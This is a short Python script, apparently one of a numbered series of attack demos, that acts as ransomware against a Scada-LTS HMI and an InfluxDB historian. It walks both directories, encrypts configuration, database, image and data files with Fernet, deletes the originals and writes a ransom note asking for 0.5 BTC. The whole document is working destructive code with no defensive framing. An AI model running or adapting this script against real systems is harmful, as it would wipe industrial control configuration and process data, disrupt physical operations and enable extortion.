import os
import time
from pathlib import Path
from cryptography.fernet import Fernet

print("=== Атака 7: Ransomware срещу SCADA HMI & Historian ===\n")

key = Fernet.generate_key()
cipher = Fernet(key)

TARGET_PATHS = [
    "/opt/tomcat9/webapps/Scada-LTS",
    "/var/lib/influxdb"
]

encrypted_count = 0

for base_path in TARGET_PATHS:
    for root, dirs, files in os.walk(base_path):
        for file in files:
            if file.endswith(('.properties', '.xml', '.db', '.png', '.csv', '.json')):
                file_path = Path(root) / file
                try:
                    with open(file_path, 'rb') as f:
                        data = f.read()
                    encrypted = cipher.encrypt(data)
                    with open(str(file_path) + '.encrypted', 'wb') as f:
                        f.write(encrypted)
                    os.remove(file_path)
                    encrypted_count += 1
                    print(f"🔒 Зашифрован: {file}")
                except:
                    pass

# Ransom note
ransom = f"""
SCADA SYSTEM RANSOMWARE ATTACK

All HMI configuration and Historian data have been encrypted.

Payment: 0.5 BTC
Wallet: bc1qxy2kdyk2s3zq3zq3zq3zq3zq3zq3zq3zq3zq

Contact: ransomware@evil.com

Decryption key: {key.decode()}

You have 24 hours.
"""

with open("/tmp/RANSOM_NOTE.txt", "w") as f:
    f.write(ransom)

print(f"\n💰 Атаката завърши. {encrypted_count} файла са шифровани.")
print("Ransom note: /tmp/RANSOM_NOTE.txt")
print("Scada-LTS и Grafana са компрометирани.")
